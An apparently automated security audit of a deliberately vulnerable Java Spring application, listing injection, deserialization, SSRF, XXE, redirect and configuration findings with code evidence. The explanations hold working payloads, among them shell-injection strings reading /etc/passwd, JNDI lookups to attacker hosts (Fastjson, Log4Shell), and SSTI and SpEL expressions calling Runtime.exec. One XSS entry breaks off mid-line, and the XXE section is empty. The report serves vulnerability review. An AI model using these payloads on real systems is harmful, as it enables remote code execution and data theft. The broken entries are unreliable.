
## src/main/java/org/joychou/RMI/Server.java

### [HIGH] Unauthenticated RMI registry allows remote binding/rebinding and denial of service
- **File**: `src/main/java/org/joychou/RMI/Server.java:20-22`
- **CWE**: CWE-306
- **Evidence**:
```
LocateRegistry.createRegistry(1099);
Registry registry = LocateRegistry.getRegistry();
registry.bind("Hello", stub);
```
- **Explanation**: The RMI registry is created on all interfaces without a `SecurityManager`, authentication, or network access control. Java's `RegistryImpl` only restricts `bind`, `rebind`, and `unbind` when a security manager is installed; without one, any remote client can connect to port 1099 and replace the `"Hello"` binding with an attacker-controlled remote object or remove it entirely. This allows redirection of RMI clients to malicious stubs (potentially leading to code execution on those clients) and denial of service.

### [HIGH] Insecure deserialization on exposed RMI registry
- **File**: `src/main/java/org/joychou/RMI/Server.java:20`
- **CWE**: CWE-502
- **Evidence**:
```
LocateRegistry.createRegistry(1099);
```
- **Explanation**: The RMI registry accepts Java serialized objects from remote clients. No `ObjectInputFilter` is configured and the registry is exposed on all interfaces. An attacker can send crafted serialized payloads to port 1099 to trigger unsafe deserialization. If the JDK is unpatched or any gadget class is on the classpath, this results in remote code execution. Even on newer JDKs, relying on default JVM filters without explicit configuration is a concrete security weakness for an intentionally exposed RMI service.

## src/main/java/org/joychou/controller/CommandInject.java

### [CRITICAL] OS Command Injection in `/codeinject` endpoint
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:27`
- **CWE**: CWE-78
- **Evidence**:
```
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
```
- **Explanation**: The `filepath` request parameter is concatenated into a shell command executed via `sh -c`. An attacker can send `GET /codeinject?filepath=/tmp;cat /etc/passwd` or use backticks/`$()` to execute arbitrary OS commands as the application user. This results in full remote code execution and server compromise.

### [CRITICAL] OS Command Injection in `/codeinject/host` endpoint via Host header
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:44`
- **CWE**: CWE-78
- **Evidence**:
```
String[] cmdList = new String[]{"sh", "-c", "curl " + host};
```
- **Explanation**: The `Host` request header is concatenated into a shell command executed via `sh -c`. An attacker can send a request such as `Host: ;cat${IFS}/etc/passwd` or `Host: ;id` to execute arbitrary OS commands. Since the `Host` header is attacker-controlled, this is directly exploitable and leads to remote code execution.

## src/main/java/org/joychou/controller/Cors.java

### [HIGH] CORS misconfiguration – arbitrary Origin reflected with credentials
- **File**: `src/main/java/org/joychou/controller/Cors.java:28`
- **CWE**: CWE-346
- **Evidence**:
```java
String origin = request.getHeader("origin");
response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
```
- **Explanation**: The `Origin` request header is copied verbatim into `Access-Control-Allow-Origin` and `Access-Control-Allow-Credentials` is set to `true`. A malicious website can send a cross-origin `fetch` with `credentials: "include"`; the browser will include the victim’s cookies, and the server will answer with `Access-Control-Allow-Origin: https://attacker.com` plus `Allow-Credentials: true`. This makes the browser expose the response to the attacker’s JavaScript, allowing theft of any data returned by the endpoint (here, the returned JSON contains PII such as name and phone number). If the endpoint were protected by cookie-based authentication, this would directly enable account/data compromise.

### [MEDIUM] CORS wildcard on endpoint returning personal data
- **File**: `src/main/java/org/joychou/controller/Cors.java:36`
- **CWE**: CWE-942
- **Evidence**:
```java
response.setHeader("Access-Control-Allow-Origin", "*");
```
- **Explanation**: The endpoint returns personal data (`name`, `phone`) and sets `Access-Control-Allow-Origin: *`, allowing any website to read the response cross-origin. Although no credentials are allowed, the wildcard removes same-origin policy protection for this endpoint. A malicious page can silently `fetch()` the URL and exfiltrate the returned PII without the user understanding that a third-party site accessed the data. This is an overly permissive cross-domain whitelist configuration.

## src/main/java/org/joychou/controller/Deserialize.java

### [CRITICAL] Unsafe Java deserialization of attacker-controlled cookie
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:45-50`
- **CWE**: CWE-502
- **Evidence**:
```java
String rememberMe = cookie.getValue();
byte[] decoded = Base64.getDecoder().decode(rememberMe);

ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);
ObjectInputStream in = new ObjectInputStream(bytes);
in.readObject();
in.close();
```
- **Explanation**: The `rememberMe` cookie value is Base64-decoded and passed directly to `ObjectInputStream.readObject()` without any validation or class allow/denylist. An attacker can supply a serialized gadget chain (e.g., CommonsCollections) in the cookie, leading to arbitrary code execution on the server. The endpoint is explicitly reachable at `/deserialize/rememberMe/vuln`.

### [CRITICAL] Unsafe Jackson polymorphic deserialization via default typing
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:89-94`
- **CWE**: CWE-502
- **Evidence**:
```java
@RequestMapping("/jackson")
public void Jackson(String payload) {
    ObjectMapper mapper = new ObjectMapper();
    mapper.enableDefaultTyping();
    try {
        Object obj = mapper.readValue(payload, Object.class);
        mapper.writeValueAsString(obj);
    } catch (IOException e) {
        e.printStackTrace();
    }
}
```
- **Explanation**: `enableDefaultTyping()` enables polymorphic deserialization with no allowlist, and the attacker-controlled `payload` parameter is deserialized into `Object.class`. This allows an attacker to specify arbitrary gadget classes in the JSON payload, such as JNDI/JdbcRowSetImpl or other gadget chains, resulting in remote code execution or SSRF/JNDI injection. The included comment even shows a concrete `JndiRealmFactory` payload, confirming the intended attack surface.

## src/main/java/org/joychou/controller/Fastjson.java

### [CRITICAL] Unsafe Fastjson deserialization leads to remote code execution
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:23`
- **CWE**: CWE-502
- **Evidence**:
```java
JSONObject ob = JSON.parseObject(params);
```
- **Explanation**: The `params` request body is supplied directly by the attacker and passed to `JSON.parseObject` without any type allowlist, SafeMode, or version/autoType hardening. Fastjson’s `@type` mechanism allows an attacker to instantiate arbitrary gadget classes during parsing. For example, a POST body such as `{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://attacker/Exploit","autoCommit":true}` can trigger a JNDI lookup and load malicious remote code, resulting in full remote code execution on the server. The `main` method in the same file even demonstrates the intended exploitability of Fastjson with a `TemplatesImpl` payload. The controller endpoint therefore exposes an unauthenticated RCE vulnerability.

## src/main/java/org/joychou/controller/FileUpload.java

### [HIGH] Path traversal / arbitrary file write in unrestricted file upload
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:62`
- **CWE**: CWE-22
- **Evidence**:
```
Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: `file.getOriginalFilename()` is fully attacker-controlled and is concatenated to `/tmp/` without normalization or validation. An attacker can submit a filename such as `../../../../opt/app/webapps/ROOT/shell.jsp` to write attacker-controlled content outside `/tmp`. Because this endpoint has no extension or content restrictions, this can lead to arbitrary file write and, if the destination is web-accessible/executable, remote code execution.

### [HIGH] Path traversal in picture upload leading to arbitrary file deletion/overwrite
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:92,107,125,136,144`
- **CWE**: CWE-22
- **Evidence**:
```
String filePath = UPLOADED_FOLDER + fileName;
...
deleteFile(filePath);
...
Path path = Paths.get(UPLOADED_FOLDER + multifile.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: The picture upload endpoint also builds the destination path directly from the user-controlled `getOriginalFilename()` without sanitizing `../` sequences. The suffix/MIME/image validation does not prevent path traversal. If validation fails, `deleteFile(filePath)` deletes an arbitrary existing file outside `/tmp`; if validation passes, `Files.write` overwrites/creates an arbitrary file with the uploaded image bytes. Both operations are limited only by the application process's filesystem permissions.

## src/main/java/org/joychou/controller/Jwt.java

### [MEDIUM] Sensitive JWT cookie missing the HttpOnly flag
- **File**: `src/main/java/org/joychou/controller/Jwt.java:40-45`
- **CWE**: CWE-1004
- **Evidence**:
```java
Cookie cookie = new Cookie(COOKIE_NAME, token);

cookie.setMaxAge(86400);    // 1 DAY
cookie.setPath("/");
cookie.setSecure(true);
response.addCookie(cookie);
```
- **Explanation**: The authentication JWT is stored in a cookie without the `HttpOnly` flag. If any XSS vulnerability exists elsewhere in the application, an attacker can steal the JWT via `document.cookie` and impersonate the victim. The cookie should be created with `cookie.setHttpOnly(true)`.

## src/main/java/org/joychou/controller/Log4j.java

### [CRITICAL] Log4Shell – Log4j JNDI injection leading to remote code execution
- **File**: `src/main/java/org/joychou/controller/Log4j.java:20`
- **CWE**: CWE-502
- **Evidence**:
```java
@RequestMapping(value = "/log4j")
public String log4j(String token) {
    logger.error(token);
    return token;
}
```
- **Explanation**: The `token` request parameter is passed unsanitized to `logger.error()`. If the application uses a Log4j version affected by CVE-2021-44228 (2.0 through 2.14.1), an attacker can submit a value such as `${jndi:ldap://attacker.example.com/exploit}`. Log4j will perform the JNDI lookup and load a remote Java class, resulting in arbitrary remote code execution on the server. This is a critical unauthenticated RCE vulnerability. The application must be upgraded to a patched Log4j version (2.17.1+ or 3.x) and the JNDI lookup feature should be disabled if not required.

## src/main/java/org/joychou/controller/PathTraversal.java

### [HIGH] Arbitrary file read via path traversal
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:24`
- **CWE**: CWE-22
- **Evidence**:
```java
@GetMapping("/path_traversal/vul")
public String getImage(String filepath) throws IOException {
    return getImgBase64(filepath);
}
...
File f = new File(imgFile);
if (f.exists() && !f.isDirectory()) {
    byte[] data = Files.readAllBytes(Paths.get(imgFile));
    return new String(Base64.encodeBase64(data));
}
```
- **Explanation**: The `/path_traversal/vul` endpoint passes the user-controlled `filepath` parameter directly to `getImgBase64()`, which uses it to construct a `File` and read its contents with no path validation or sanitization. An attacker can request `../../../../etc/passwd` (or any readable file) and receive the file contents base64-encoded in the HTTP response. This allows arbitrary local file disclosure, including application source code, configuration files, or credentials, and may enable further compromise. The `/path_traversal/sec` endpoint uses `SecurityUtil.pathFilter`, but the vulnerable endpoint does not.

## src/main/java/org/joychou/controller/QLExpress.java

### [CRITICAL] Expression Language Injection leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:26`
- **CWE**: CWE-917
- **Evidence**:
```java
String express = WebUtils.getRequestBody(req);
System.out.println(express);
ExpressRunner runner = new ExpressRunner();
DefaultContext<String, Object> context = new DefaultContext<String, Object>();
Object r = runner.execute(express, context, null, true, false);
System.out.println(r);
return r.toString();
```
- **Explanation**: The `/vuln1` endpoint passes the raw HTTP request body directly to `ExpressRunner.execute(...)` without enabling QLExpress security restrictions (`QLExpressRunStrategy.setForbidInvokeSecurityRiskMethods`). QLExpress can instantiate arbitrary Java classes and invoke arbitrary methods, so an attacker can submit an expression such as `new java.net.URLClassLoader([new java.net.URL("http://attacker/")]).loadClass("Evil").newInstance()` or `Runtime.getRuntime().exec("id")` to execute arbitrary OS commands with the application's privileges. The `/sec` endpoint’s security strategy is not applied to `/vuln1`, and the global security flag is off by default.

## src/main/java/org/joychou/controller/Rce.java

### [CRITICAL] OS command injection in `/rce/runtime/exec`
- **File**: `src/main/java/org/joychou/controller/Rce.java:36`
- **CWE**: CWE-78
- **Evidence**:
```java
@GetMapping("/runtime/exec")
public String CommandExec(String cmd) {
    Runtime run = Runtime.getRuntime();
    ...
    Process p = run.exec(cmd);
```
- **Explanation**: The `cmd` request parameter is passed directly to `Runtime.exec()` with no validation or authentication. An attacker can call `/rce/runtime/exec?cmd=id` or any other system command and execute arbitrary OS commands on the server.

### [CRITICAL] OS command injection in `/rce/ProcessBuilder`
- **File**: `src/main/java/org/joychou/controller/Rce.java:68`
- **CWE**: CWE-78
- **Evidence**:
```java
@GetMapping("/ProcessBuilder")
public String processBuilder(String cmd) {
    ...
    String[] arrCmd = {"/bin/sh", "-c", cmd};
    ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
    Process p = processBuilder.start();
```
- **Explanation**: The `cmd` parameter is placed into `/bin/sh -c` and executed. This gives an unauthenticated attacker full shell access, including command chaining with `;`, `|`, `&&`, etc.

### [CRITICAL] Remote code execution via JavaScript engine in `/rce/jscmd`
- **File**: `src/main/java/org/joychou/controller/Rce.java:99`
- **CWE**: CWE-94
- **Evidence**:
```java
@GetMapping("/jscmd")
public void jsEngine(String jsurl) throws Exception{
    ScriptEngine engine = new ScriptEngineManager().getEngineByName("js");
    Bindings bindings = engine.getBindings(ScriptContext.ENGINE_SCOPE);
    String cmd = String.format("load(\"%s\")", jsurl);
    engine.eval(cmd, bindings);
}
```
- **Explanation**: An attacker controls `jsurl`, which is loaded and evaluated by the JavaScript engine. Nashorn exposes Java classes to scripts, so loading a malicious remote JS file results in arbitrary Java/OS command execution on the server.

### [CRITICAL] Unsafe SnakeYAML deserialization in `/rce/vuln/yarm`
- **File**: `src/main/java/org/joychou/controller/Rce.java:112`
- **CWE**: CWE-502
- **Evidence**:
```java
@GetMapping("/vuln/yarm")
public void yarm(String content) {
    Yaml y = new Yaml();
    y.load(content);
}
```
- **Explanation**: The `content` parameter is deserialized with SnakeYAML's default constructor, which allows arbitrary Java type instantiation. An attacker can supply a malicious YAML payload such as `!!javax.script.ScriptEngineManager` to achieve remote code execution. The `/sec/yarm` endpoint uses `SafeConstructor`, but this vulnerable endpoint does not.

### [CRITICAL] Remote code execution via GroovyShell in `/rce/groovy`
- **File**: `src/main/java/org/joychou/controller/Rce.java:128`
- **CWE**: CWE-94
- **Evidence**:
```java
@GetMapping("groovy")
public void groovyshell(String content) {
    GroovyShell groovyShell = new GroovyShell();
    groovyShell.evaluate(content);
}
```
- **Explanation**: The `content` parameter is evaluated directly as a Groovy script. An attacker can send arbitrary Groovy code, e.g. `"open -a Calculator".execute()`, to execute arbitrary commands on the server.

## src/main/java/org/joychou/controller/SQLI.java

### [HIGH] SQL Injection in JDBC Statement query
- **File**: `src/main/java/org/joychou/controller/SQLI.java:65`
- **CWE**: CWE-89
- **Evidence**:
```java
String sql = "select * from users where username = '" + username + "'";
Statement statement = con.createStatement();
logger.info(sql);
ResultSet rs = statement.executeQuery(sql);
```
- **Explanation**: The `username` request parameter is concatenated directly into the SQL query without parameterization. An attacker can inject SQL such as `joychou' or '1'='1` to bypass the `WHERE` clause, or use UNION-based payloads to extract arbitrary data. The query results are returned in the HTTP response.

### [HIGH] SQL Injection via string concatenation in PreparedStatement
- **File**: `src/main/java/org/joychou/controller/SQLI.java:149`
- **CWE**: CWE-89
- **Evidence**:
```java
String sql = "select * from users where username = '" + username + "'";
PreparedStatement st = con.prepareStatement(sql);
logger.info(st.toString());
ResultSet rs = st.executeQuery();
```
- **Explanation**: Although `PreparedStatement` is used, the user input is concatenated into the SQL string before `prepareStatement()` is called, so the input is not bound as a parameter. This endpoint is vulnerable to the same SQL injection as the `Statement` variant, e.g. `username=joychou' or 'a'='a`.

### [HIGH] SQL Injection in MyBatis query (vuln01)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:183`
- **CWE**: CWE-89
- **Evidence**:
```java
return userMapper.findByUserNameVuln01(username);
```
- **Explanation**: The controller passes the unvalidated `username` parameter directly to a MyBatis mapper method whose SQL uses `${}` (confirmed by the endpoint comments and generated SQL). This allows SQL injection, e.g. `username=joychou' or '1'='1`, returning all users.

### [HIGH] SQL Injection in MyBatis LIKE query (vuln02)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:193`
- **CWE**: CWE-89
- **Evidence**:
```java
return userMapper.findByUserNameVuln02(username);
```
- **Explanation**: Same issue as `vuln01`. The `username` parameter reaches a `${}`-based MyBatis query. The comment shows the vulnerable SQL: `select * from users where username like '%joychou' or '1'='1%'`.

### [HIGH] SQL Injection in MyBatis ORDER BY (vuln03)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:203`
- **CWE**: CWE-89
- **Evidence**:
```java
return userMapper.findByUserNameVuln03(sort);
```
- **Explanation**: The `sort` parameter is passed unsanitized into an ORDER BY clause built with `${}`. An attacker can inject payloads such as `sort=id desc--` to alter the query, or use time/error-based payloads for blind SQL injection.

## src/main/java/org/joychou/controller/SSRF.java

### [CRITICAL] SSRF and arbitrary file read via unvalidated URL in `/urlConnection/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:46`
- **CWE**: CWE-918
- **Evidence**:
```java
@RequestMapping(value = "/urlConnection/vuln", method = {RequestMethod.POST, RequestMethod.GET})
public String URLConnectionVuln(String url) {
    return HttpUtils.URLConnection(url);
}
```
- **Explanation**: The `url` request parameter is passed directly to `HttpUtils.URLConnection` with no protocol or host validation. As the comment in the code states, protocols such as `file`, `ftp`, `http`, `https`, `jar`, and `netdoc` are supported. An unauthenticated attacker can request `file:///etc/passwd` to read arbitrary local files, or target internal HTTP services such as cloud metadata endpoints, and the response is returned to the attacker.

---

### [HIGH] SSRF in `/HttpURLConnection/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:89`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/HttpURLConnection/vuln")
public String httpURLConnectionVuln(@RequestParam String url) {
    return HttpUtils.HttpURLConnection(url);
}
```
- **Explanation**: The `url` parameter is passed directly to `HttpUtils.HttpURLConnection` without any SSRF protection. An attacker can make the server connect to arbitrary internal hosts, ports, or cloud metadata endpoints, and the response body is returned to the attacker.

---

### [CRITICAL] SSRF and arbitrary file read via `/openStream`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:130`
- **CWE**: CWE-918
- **Evidence**:
```java
URL u = new URL(url);
int length;
byte[] bytes = new byte[1024];
inputStream = u.openStream(); // send request
outputStream = response.getOutputStream();
while ((length = inputStream.read(bytes)) > 0) {
    outputStream.write(bytes, 0, length);
}
```
- **Explanation**: The `url` parameter is used directly in `new URL(url).openStream()` with no validation. Because `URL.openStream()` supports the `file` protocol, an attacker can read arbitrary local files by requesting `file:///etc/passwd`. It can also be used to access internal HTTP services, and the content is streamed back to the attacker.

---

### [HIGH] SSRF in `/HttpSyncClients/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:267`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/HttpSyncClients/vuln")
public String HttpSyncClients(@RequestParam("url") String url) {
    return HttpUtils.HttpAsyncClients(url);
}
```
- **Explanation**: The attacker-controlled `url` is passed to `HttpUtils.HttpAsyncClients` without any SSRF check. This allows the server to make requests to arbitrary internal addresses, including RFC1918 addresses and cloud metadata endpoints, and return the result to the attacker.

---

### [HIGH] SSRF in `/restTemplate/vuln1`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:281`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/restTemplate/vuln1")
public String RestTemplateUrlBanRedirects(String url){
    HttpHeaders headers = new HttpHeaders();
    headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
    return httpService.RequestHttpBanRedirects(url, headers);
}
```
- **Explanation**: The `url` parameter is passed to `httpService.RequestHttpBanRedirects` without validation. Even though redirects may be blocked, the initial request can still target arbitrary internal HTTP endpoints, making it an SSRF vulnerability.

---

### [HIGH] SSRF in `/restTemplate/vuln2`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:289`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/restTemplate/vuln2")
public String RestTemplateUrl(String url){
    HttpHeaders headers = new HttpHeaders();
    headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
    return httpService.RequestHttp(url, headers);
}
```
- **Explanation**: The `url` parameter is passed to `httpService.RequestHttp` without any SSRF protection. An attacker can target internal services and read their responses, including cloud metadata endpoints.

---

### [HIGH] SSRF in `/hutool/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:300`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/hutool/vuln")
public String hutoolHttp(String url){
    return HttpUtil.get(url);
}
```
- **Explanation**: The `url` parameter is passed directly to Hutool's `HttpUtil.get(url)` with no validation. This allows unauthenticated SSRF to arbitrary internal hosts and services.

---

### [HIGH] SSRF via DNS rebinding / TOCTOU in `/dnsrebind/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:311`
- **CWE**: CWE-918
- **Evidence**:
```java
java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
    return "Dangerous url";
}
return HttpUtil.get(url);
```
- **Explanation**: The URL is validated once by `SecurityUtil.checkSSRFWithoutRedirect(url)`, and then fetched separately by `HttpUtil.get(url)`. These are two separate DNS resolutions. An attacker who controls DNS can return a safe public IP during the validation check and an internal IP (e.g., `169.254.169.254`) during the actual fetch. The DNS TTL is set to zero to make the rebinding practical. This bypasses the SSRF check and gives the attacker access to internal resources.

## src/main/java/org/joychou/controller/SSTI.java

### [CRITICAL] Server-Side Template Injection (SSTI) leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/SSTI.java:37`
- **CWE**: CWE-1336
- **Evidence**:
```java
@GetMapping("/velocity")
public void velocity(String template) {
    Velocity.init();

    VelocityContext context = new VelocityContext();

    context.put("author", "Elliot A.");
    context.put("address", "217 E Broadway");
    context.put("phone", "555-1337");

    StringWriter swOut = new StringWriter();
    Velocity.evaluate(context, swOut, "test", template);
}
```
- **Explanation**: The `template` request parameter is passed directly to `Velocity.evaluate()` without any sanitization or allow-listing. Velocity templates can invoke arbitrary Java methods through reflection, so an attacker can craft a payload such as `#set($e="e");$e.getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec("id")` to execute arbitrary OS commands on the server. This results in full remote code execution with the privileges of the application process.

## src/main/java/org/joychou/controller/SpEL.java

### [CRITICAL] SpEL Injection leading to Remote Code Execution (vuln1)
- **File**: `src/main/java/org/joychou/controller/SpEL.java:27`
- **CWE**: CWE-917
- **Evidence**:
```java
@RequestMapping("/spel/vuln1")
public String spel_vuln1(String value) {
    ExpressionParser parser = new SpelExpressionParser();
    return parser.parseExpression(value).getValue().toString();
}
```
- **Explanation**: The `value` request parameter is parsed as a SpEL expression and evaluated without a restricted evaluation context, so Spring uses the default `StandardEvaluationContext`. An attacker can send a payload such as `T(java.lang.Runtime).getRuntime().exec("id")` to achieve arbitrary command execution on the server.

### [CRITICAL] SpEL Injection leading to Remote Code Execution (vuln2)
- **File**: `src/main/java/org/joychou/controller/SpEL.java:37-41`
- **CWE**: CWE-917
- **Evidence**:
```java
@RequestMapping("spel/vuln2")
public String spel_vuln2(String value) {
    StandardEvaluationContext context = new StandardEvaluationContext();
    SpelExpressionParser parser = new SpelExpressionParser();
    Expression expression = parser.parseExpression(value, new TemplateParserContext());
    Object x = expression.getValue(context);    // trigger vulnerability point
    return x.toString();   // response
}
```
- **Explanation**: The `value` parameter is evaluated with `TemplateParserContext` and a `StandardEvaluationContext`, which allows arbitrary type references and method invocation. An attacker can submit `#{T(java.lang.Runtime).getRuntime().exec('id')}` to execute operating system commands, resulting in full remote code execution.

## src/main/java/org/joychou/controller/URLRedirect.java

### [MEDIUM] Open redirect in Spring redirect view
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:33`
- **CWE**: CWE-601
- **Evidence**:
```
return "redirect:" + url;
```
- **Explanation**: The `url` request parameter is concatenated into a Spring `redirect:` view without validation. An attacker can request `/urlRedirect/redirect?url=http://evil.com` or `//evil.com`, causing the server to redirect the victim to an attacker-controlled site. This enables phishing and can bypass URL-based controls.

### [MEDIUM] Open redirect via Location header
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:45`
- **CWE**: CWE-601
- **Evidence**:
```
response.setHeader("Location", url);
```
- **Explanation**: The `url` parameter is written directly into the `Location` header with a 301 status. An attacker can supply an arbitrary external URL, e.g. `http://evil.com`, and the response will redirect the victim to that URL.

### [MEDIUM] Open redirect via sendRedirect
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:56`
- **CWE**: CWE-601
- **Evidence**:
```
response.sendRedirect(url);
```
- **Explanation**: The `url` parameter is passed directly to `HttpServletResponse.sendRedirect`. An attacker can supply `http://evil.com` or `//evil.com` to redirect users to an external site, enabling phishing and other redirect-based attacks.

### [HIGH] Unvalidated forward to internal paths
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:68`
- **CWE**: CWE-284
- **Evidence**:
```
RequestDispatcher rd = request.getRequestDispatcher(url);
...
rd.forward(request, response);
```
- **Explanation**: The `url` parameter is passed directly to `RequestDispatcher.forward`. Although this is not an external redirect, an attacker can target any internal path, such as `/urlRedirect/forward?url=/admin`. Because the request is dispatched server-side, access-control filters that are not registered for `FORWARD` dispatches (e.g., Spring Security filters) may be bypassed. The forward target must be restricted to an allowlist.

## src/main/java/org/joychou/controller/XSS.java

### [HIGH] Reflected XSS in `reflect` endpoint
- **File**: `src/main/java/org/joychou/controller/XSS.java:29-30`
- **CWE**: CWE-79
- **Evidence**:
```
public static String reflect(String x

## src/main/java/org/joychou/controller/XStreamRce.java

### [CRITICAL] Insecure deserialization in XStream with unrestricted type permissions (RCE)
- **File**: `src/main/java/org/joychou/controller/XStreamRce.java:27-29`
- **CWE**: CWE-502
- **Evidence**:
```java
XStream xstream = new XStream(new DomDriver());
xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
xstream.fromXML(xml);
```
- **Explanation**: The endpoint `/xstream` deserializes attacker-controlled XML directly using XStream. `AnyTypePermission.ANY` explicitly permits deserialization of arbitrary classes, disabling XStream's default type restrictions. An attacker can submit a crafted XML payload containing a gadget chain (e.g., `ProcessBuilder`, `TemplatesImpl`, or other known XStream gadgets) to execute arbitrary OS commands on the server. This results in full remote code execution with the privileges of the application process.

## src/main/java/org/joychou/controller/XXE.java



## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java

### [HIGH] XML External Entity (XXE) injection in OOXML parsing
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-611
- **Evidence**:
```java
XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: The uploaded `.xlsx` file is parsed by Apache POI without any explicit hardening of the underlying XML parser. An attacker can craft a malicious XLSX archive containing an XML sheet with an external entity definition (e.g., `<!DOCTYPE x [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>`). When `XSSFWorkbook` parses the file, the vulnerable POI XML parser resolves the external entity and its content can be included in cell values, which are then returned in the response. This allows local file disclosure, internal network probing/SSRF, and denial of service via entity expansion. The code comment confirms the affected POI versions (`3.10` or below for XXE, `3.14` or below for DoS), and no secure XML processing configuration is applied.

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java

### [HIGH] XML External Entity (XXE) injection in xlsx-streamer parser
- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java:36`
- **CWE**: CWE-611
- **Evidence**:
```java
@PostMapping("/readxlsx")
public void xllx_streamer_xxe(MultipartFile file) throws IOException {
    StreamingReader.builder().open(file.getInputStream());
}
```
- **Explanation**: The application passes an attacker-controlled XLSX file directly to `StreamingReader.builder().open(...)`. `xlsx-streamer` versions below 2.1.0 do not disable XML external entity processing when parsing the XLSX XML parts (e.g., `xl/workbook.xml`). An attacker can upload a crafted XLSX containing a malicious `DOCTYPE` with an external entity that references local files or internal URLs. When the file is parsed, the XML parser resolves the entity, allowing arbitrary file disclosure (e.g., `/etc/passwd`), internal network probing/SSRF, or denial of service. The code comment itself confirms the fix is to upgrade to `xlsx-streamer` 2.1.0 or above, indicating the vulnerable pattern is present.

## src/main/java/org/joychou/security/WebSecurityConfig.java

### [HIGH] Hardcoded credentials in in-memory authentication
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:112-114`
- **CWE**: CWE-798
- **Evidence**:
```
auth
        .inMemoryAuthentication()
        .withUser("joychou").password("joychou123").roles("USER").and()
        .withUser("admin").password("admin123").roles("USER", "ADMIN");
```
- **Explanation**: The application defines in-memory users with hardcoded plaintext passwords. Anyone who can read the source code (or a decompiled artifact) can authenticate as `admin` with password `admin123` and obtain the `ADMIN` role. If this configuration is deployed, it provides a trivial backdoor into the application.

### [HIGH] Regex request matcher bypass (CVE-2022-22978)
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:79`
- **CWE**: CWE-863
- **Evidence**:
```
.regexMatchers("/black_path.*").denyAll()
```
- **Explanation**: In Spring Security versions affected by CVE-2022-22978, `RegexRequestMatcher` compiles the regex without `Pattern.DOTALL`, so the `.` in `.*` does not match newline characters. An attacker can request `/black_path%0a` (or `%0d`) and the rule will not match, bypassing `denyAll()`. The request then falls through to `anyRequest().authenticated()` and is allowed for any authenticated user, breaking the intended access control for `/black_path`.

### [MEDIUM] CSRF protection disabled by default and limited to POST
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:31-32,53-56`
- **CWE**: CWE-352
- **Evidence**:
```
@Value("${joychou.security.csrf.enabled}")
private Boolean csrfEnabled = false;
...
if (!csrfEnabled) {
    return false;
}
return allowedMethods.contains(request.getMethod());
```
- **Explanation**: The default value of `csrfEnabled` is `false`; if the `joychou.security.csrf.enabled` property is not explicitly set, the CSRF matcher returns `false` for every request, completely disabling CSRF protection. Additionally, `csrfMethod` defaults to `{"POST"}`, so even when enabled, state-changing requests using other methods such as PUT, DELETE, or PATCH are not CSRF-protected. An attacker can therefore perform cross-site state-changing requests if the application exposes such endpoints.

## src/main/resources/logback-online.xml

### [MEDIUM] Insecure JMX configuration allows runtime logging reconfiguration
- **File**: `src/main/resources/logback-online.xml:11`
- **CWE**: CWE-284
- **Evidence**:
```
<jmxConfigurator/>
```
- **Explanation**: The `<jmxConfigurator/>` element registers a JMX MBean that permits runtime modification of the Logback configuration. If the application’s JMX endpoint is exposed (for example, through the Java remote management agent or an application server), an attacker who can reach it may change log levels to TRACE/DEBUG to leak sensitive data, add malicious appenders, or reconfigure logging to cause denial of service. This is an insecure configuration unless JMX is strictly firewalled and authenticated. Remove this element or restrict JMX access with strong authentication and authorization.
